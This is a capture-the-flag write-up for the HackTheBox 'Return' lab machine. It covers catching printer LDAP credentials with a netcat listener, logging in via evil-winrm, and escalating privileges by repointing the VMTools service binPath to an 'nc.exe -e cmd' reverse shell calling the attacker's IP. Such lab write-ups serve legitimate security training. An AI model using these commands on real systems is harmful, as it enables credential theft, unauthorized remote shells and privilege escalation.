---
title: "Return HackTheBox Writeup: Printer Credentials and Server Operators"
description: >-
  Return HackTheBox Easy Windows machine writeup covering Network Printer Abuse,
  Abusing Server Operators Group, Service Configuration Handling, with practical
  enumeration, exploitation, foothold, and p
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - return
  - network-printer-abuse
  - abusing-server-operators-group
  - service-configuration-handling
  - penetration-testing
  - privilege-escalation
---

# Return

{% embed url="https://app.hackthebox.com/machines/Return" %}

{% hint style="warning" %}
**Skills:**

* Network Printer Abuse
* Abusing Server Operators Group
* Service Configuration Handling
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2439).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2440).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.108 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2441).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (2442).png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,5985,9389,47001,49664,49665,49666,49668,49671,49674,49675,49679,49682,4969 10.10.11.108 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2443).png" alt=""><figcaption></figcaption></figure>

To resolve domain names to IP addresses via DNS, the domain name associated with its IP address is inserted into the `/etc/hosts` file

<figure><img src="../../../.gitbook/assets/image (2444).png" alt="" width="563"><figcaption></figcaption></figure>

#### Port 80:

<figure><img src="../../../.gitbook/assets/image (2445).png" alt=""><figcaption></figcaption></figure>

## Network Printer Abuse

In port 80 settings, a server configuration pointing to `print.return.local` via port 389 is discovered.

<figure><img src="../../../.gitbook/assets/image (2446).png" alt=""><figcaption></figcaption></figure>

**Listen to Port 389**/ By placing `netcat` on the 389 port

```bash
nc -nlvp 389
```

* A connection is received, revealing the credentials of a `svc-printer` user with the `1edFg43012!!` password.

<figure><img src="../../../.gitbook/assets/image (2447).png" alt="" width="542"><figcaption></figcaption></figure>

**Identifier verification with WinRM**

As the WinRM port (5985) is open, the IDs are checked with `crackmapexec`:

```bash
crackmapexec winrm 10.10.11.108 -u 'svc-printer' -p '1edFg43012!!'
```

* The "pwned" answer confirms the validity of the credentials.

<figure><img src="../../../.gitbook/assets/image (2448).png" alt=""><figcaption></figcaption></figure>

**Login via Evil-WinRM**

Using `evil-winrm` to get a shell session with `svc-printer`:

<pre class="language-bash"><code class="lang-bash"><strong>evil-winrm -i 10.10.11.108 -u 'svc-printer' -p '1edFg43012!!'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (2449).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2450).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation (Integrity Levels):

{% embed url="https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/integrity-levels" %}

**Audit of the Groups of Members**/ The `whoami /groups` command indicates that the user belongs to the `Mandatory Label/High Mandatory Level` group, allowing him to manage the services.

<figure><img src="../../../.gitbook/assets/image (2451).png" alt=""><figcaption></figcaption></figure>

**Service manipulation for privilege escalation**/ The user can potentially modify a service and restart it to execute a command with higher privileges.

<figure><img src="../../../.gitbook/assets/image (1102).png" alt=""><figcaption></figcaption></figure>

**Creation of a Service**/ An attempt to create a shell reverse service is made with `sc.exe`, but without the necessary rights:

<pre class="language-powershell"><code class="lang-powershell"><strong>sc.exe create reverse binPath="C:/Users/svc-printer/Desktop/nc.exe -e cmd 10.10.14.26 443"
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1105).png" alt=""><figcaption></figcaption></figure>

**VMTools service modification**/ To operate an existing service, `nc.exe` is transferred to the target machine, then the `VMTools` service is modified to run a shell reverse:

* **Netcat Transfer**

```bash
cp /home/jordan/Desktop/htb/artic/scripts/netcat/nc.exe .
```

```powershell
upload /home/jordan/Desktop/htb/return/content/nc.exe
```

<figure><img src="../../../.gitbook/assets/image (1104).png" alt=""><figcaption></figcaption></figure>

The idea here is to redirect the executable of a service to execute a shell reverse command, giving you potentially a session with high privileges if the service runs with `SYSTEM` privileges.

```powershell
sc.exe config VMTools binPath="C:/Users/svc-printer/Desktop/nc.exe -e cmd 10.10.14.26 443"
```

<figure><img src="../../../.gitbook/assets/image (1107).png" alt=""><figcaption></figcaption></figure>

**Restart Service**/ After configuration, the service is restarted to launch the shell:

<pre class="language-powershell"><code class="lang-powershell">sc.exe stop VMTools
<strong>sc.exe start VMTools
</strong></code></pre>

Listen to port 443 for incoming connection:

```bash
sudo rlwrap nc -nlvp 443
```

<figure><img src="../../../.gitbook/assets/image (1106).png" alt=""><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1108).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1109).png" alt="" width="536"><figcaption></figcaption></figure>
